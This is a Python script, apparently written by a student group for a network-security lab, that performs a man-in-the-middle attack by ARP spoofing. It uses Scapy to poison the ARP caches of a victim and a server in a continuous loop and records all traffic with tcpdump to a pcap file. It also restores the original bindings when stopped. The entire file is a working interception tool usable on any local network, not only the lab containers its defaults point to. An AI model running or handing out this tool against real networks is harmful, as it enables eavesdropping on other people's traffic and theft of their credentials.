#!/usr/bin/env python3
"""
MITM ARP Spoofing and Traffic Sniffer for Attacker Container
Author: Kelompok 7 - Keamanan Jaringan
"""

import argparse
import json
import os
import signal
import subprocess
import sys
import time

try:
    from scapy.all import ARP, Ether, sendp, get_if_hwaddr
except ImportError:
    print("[ERROR] Scapy is required in the attacker container.", file=sys.stderr)
    sys.exit(1)

PID_POISON_FILE = "/tmp/mitm_poison.pid"
PID_TCPDUMP_FILE = "/tmp/mitm_tcpdump.pid"
PID_INFO_FILE = "/tmp/mitm_info.json"


def get_mac(interface="eth0"):
    try:
        return get_if_hwaddr(interface)
    except Exception:
        return "02:42:ac:1c:00:14"


def resolve_mac(target_ip, iface="eth0", timeout=2):
    try:
        from scapy.all import srp1
        ans = srp1(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=target_ip), iface=iface, timeout=timeout, verbose=False)
        if ans and ARP in ans:
            return ans[ARP].hwsrc
    except Exception:
        pass
    return None


def send_poison_burst(victim_ip, victim_mac, server_ip, server_mac, attacker_mac, iface="eth0"):
    """
    Sends unsolicited ARP request + reply to both victim and server to poison their caches.
    """
    # 1. Poison Victim (make victim believe server is at attacker_mac)
    pkt_vic_req = Ether(dst=victim_mac) / ARP(
        op=1, hwsrc=attacker_mac, psrc=server_ip, hwdst=victim_mac, pdst=victim_ip
    )
    pkt_vic_rep = Ether(dst=victim_mac) / ARP(
        op=2, hwsrc=attacker_mac, psrc=server_ip, hwdst=victim_mac, pdst=victim_ip
    )
    sendp(pkt_vic_req, iface=iface, verbose=False)
    sendp(pkt_vic_rep, iface=iface, verbose=False)

    # 2. Poison Server (make server believe victim is at attacker_mac)
    pkt_srv_req = Ether(dst=server_mac) / ARP(
        op=1, hwsrc=attacker_mac, psrc=victim_ip, hwdst=server_mac, pdst=server_ip
    )
    pkt_srv_rep = Ether(dst=server_mac) / ARP(
        op=2, hwsrc=attacker_mac, psrc=victim_ip, hwdst=server_mac, pdst=server_ip
    )
    sendp(pkt_srv_req, iface=iface, verbose=False)
    sendp(pkt_srv_rep, iface=iface, verbose=False)


def send_restore_burst(victim_ip, victim_mac, server_ip, server_mac, iface="eth0", count=5):
    """
    Restores legitimate ARP bindings on both victim and server.
    """
    for _ in range(count):
        # Restore victim's view of server
        pkt_vic = Ether(dst=victim_mac) / ARP(
            op=2, hwsrc=server_mac, psrc=server_ip, hwdst=victim_mac, pdst=victim_ip
        )
        sendp(pkt_vic, iface=iface, verbose=False)

        # Restore server's view of victim
        pkt_srv = Ether(dst=server_mac) / ARP(
            op=2, hwsrc=victim_mac, psrc=victim_ip, hwdst=server_mac, pdst=server_ip
        )
        sendp(pkt_srv, iface=iface, verbose=False)
        time.sleep(0.1)


def verify_ip_forwarding():
    try:
        with open("/proc/sys/net/ipv4/ip_forward", "r", encoding="utf-8") as f:
            val = f.read().strip()
    except OSError as exc:
        print(f"[ERROR] Gagal membaca status ip_forward: {exc}", file=sys.stderr)
        sys.exit(1)
    if val != "1":
        print(
            f"[ERROR] IP forwarding tidak aktif (net.ipv4.ip_forward={val}). "
            "Pastikan sysctls net.ipv4.ip_forward: '1' aktif pada service attacker di compose.yaml.",
            file=sys.stderr,
        )
        sys.exit(1)


def start_attack(victim_ip, victim_mac, server_ip, server_mac, iface="eth0", pcap_file="/evidence/mitm.pcap", interval=1.0):
    os.umask(0o022)
    verify_ip_forwarding()
    attacker_mac = get_mac(iface)
    os.makedirs(os.path.dirname(os.path.abspath(pcap_file)), exist_ok=True)

    if not victim_mac or victim_mac == "auto":
        resolved_v = resolve_mac(victim_ip, iface=iface)
        if resolved_v:
            victim_mac = resolved_v

    if not server_mac or server_mac == "auto":
        resolved_s = resolve_mac(server_ip, iface=iface)
        if resolved_s:
            server_mac = resolved_s

    # Start tcpdump in background
    tcpdump_cmd = [
        "tcpdump", "-i", iface, "-s", "0", "-U", "-w", pcap_file,
        f"(host {victim_ip} or host {server_ip}) and not host {attacker_mac}"
    ]
    # Simple capture without restrictive filter to catch ARP and HTTP
    tcpdump_cmd = ["tcpdump", "-i", iface, "-s", "0", "-U", "-w", pcap_file]
    tcpdump_proc = subprocess.Popen(tcpdump_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    with open(PID_TCPDUMP_FILE, "w") as f:
        f.write(str(tcpdump_proc.pid))

    # Save info for restoration
    info = {
        "victim_ip": victim_ip,
        "victim_mac": victim_mac,
        "server_ip": server_ip,
        "server_mac": server_mac,
        "iface": iface,
        "pcap_file": pcap_file,
        "tcpdump_pid": tcpdump_proc.pid,
    }
    with open(PID_INFO_FILE, "w") as f:
        json.dump(info, f, indent=2)

    with open(PID_POISON_FILE, "w") as f:
        f.write(str(os.getpid()))

    print(json.dumps({
        "status": "started",
        "attacker_mac": attacker_mac,
        "victim": f"{victim_ip} ({victim_mac})",
        "server": f"{server_ip} ({server_mac})",
        "pcap_file": pcap_file,
        "tcpdump_pid": tcpdump_proc.pid,
        "poison_pid": os.getpid()
    }, indent=2))
    sys.stdout.flush()

    def handle_sig(sig, frame):
        stop_attack()
        sys.exit(0)

    signal.signal(signal.SIGINT, handle_sig)
    signal.signal(signal.SIGTERM, handle_sig)

    try:
        while True:
            send_poison_burst(victim_ip, victim_mac, server_ip, server_mac, attacker_mac, iface=iface)
            time.sleep(interval)
    except KeyboardInterrupt:
        stop_attack()


def stop_attack():
    info = {}
    if os.path.exists(PID_INFO_FILE):
        try:
            with open(PID_INFO_FILE, "r") as f:
                info = json.load(f)
        except Exception:
            pass

    victim_ip = info.get("victim_ip", "172.28.0.10")
    victim_mac = info.get("victim_mac", "02:42:ac:1c:00:0a")
    server_ip = info.get("server_ip", "172.28.0.30")
    server_mac = info.get("server_mac", "02:42:ac:1c:00:1e")
    iface = info.get("iface", "eth0")

    # Stop tcpdump
    if os.path.exists(PID_TCPDUMP_FILE):
        try:
            with open(PID_TCPDUMP_FILE, "r") as f:
                pid = int(f.read().strip())
            os.kill(pid, signal.SIGTERM)
        except Exception:
            pass
        try:
            os.remove(PID_TCPDUMP_FILE)
        except Exception:
            pass
    # Kill any leftover tcpdump
    subprocess.run(["pkill", "-f", "tcpdump"], capture_output=True, check=False)

    pcap_file = info.get("pcap_file")
    if pcap_file and os.path.exists(pcap_file):
        try:
            os.chmod(pcap_file, 0o644)
        except OSError:
            pass

    # Stop poison loop process if separate
    if os.path.exists(PID_POISON_FILE):
        try:
            with open(PID_POISON_FILE, "r") as f:
                pid = int(f.read().strip())
            if pid != os.getpid():
                os.kill(pid, signal.SIGTERM)
        except Exception:
            pass
        try:
            os.remove(PID_POISON_FILE)
        except Exception:
            pass

    # Send restore bursts
    send_restore_burst(victim_ip, victim_mac, server_ip, server_mac, iface=iface, count=5)

    if os.path.exists(PID_INFO_FILE):
        try:
            os.remove(PID_INFO_FILE)
        except Exception:
            pass

    print(json.dumps({
        "status": "stopped",
        "restored": {
            "victim": f"{victim_ip} -> {victim_mac}",
            "server": f"{server_ip} -> {server_mac}"
        }
    }, indent=2))
    sys.stdout.flush()


def main():
    parser = argparse.ArgumentParser(description="MITM ARP Poisoning Tool")
    parser.add_argument("--action", choices=["start", "stop", "poison-once", "restore"], default="start")
    parser.add_argument("--victim-ip", default="172.28.0.10")
    parser.add_argument("--victim-mac", default="auto")
    parser.add_argument("--server-ip", default="172.28.0.30")
    parser.add_argument("--server-mac", default="auto")
    parser.add_argument("--interface", default="eth0")
    parser.add_argument("--pcap-file", default="/evidence/mitm.pcap")
    parser.add_argument("--interval", type=float, default=1.0)
    args = parser.parse_args()

    if args.action == "start":
        start_attack(
            victim_ip=args.victim_ip,
            victim_mac=args.victim_mac,
            server_ip=args.server_ip,
            server_mac=args.server_mac,
            iface=args.interface,
            pcap_file=args.pcap_file,
            interval=args.interval
        )
    elif args.action in ("stop", "restore"):
        stop_attack()
    elif args.action == "poison-once":
        attacker_mac = get_mac(args.interface)
        v_mac = resolve_mac(args.victim_ip, iface=args.interface) if (not args.victim_mac or args.victim_mac == "auto") else args.victim_mac
        s_mac = resolve_mac(args.server_ip, iface=args.interface) if (not args.server_mac or args.server_mac == "auto") else args.server_mac
        if not v_mac:
            v_mac = "02:42:ac:1c:00:0a"
        if not s_mac:
            s_mac = "02:42:ac:1c:00:1e"
        send_poison_burst(args.victim_ip, v_mac, args.server_ip, s_mac, attacker_mac, iface=args.interface)
        print(json.dumps({"status": "poisoned_once", "attacker_mac": attacker_mac, "victim_mac": v_mac, "server_mac": s_mac}))


if __name__ == "__main__":
    main()
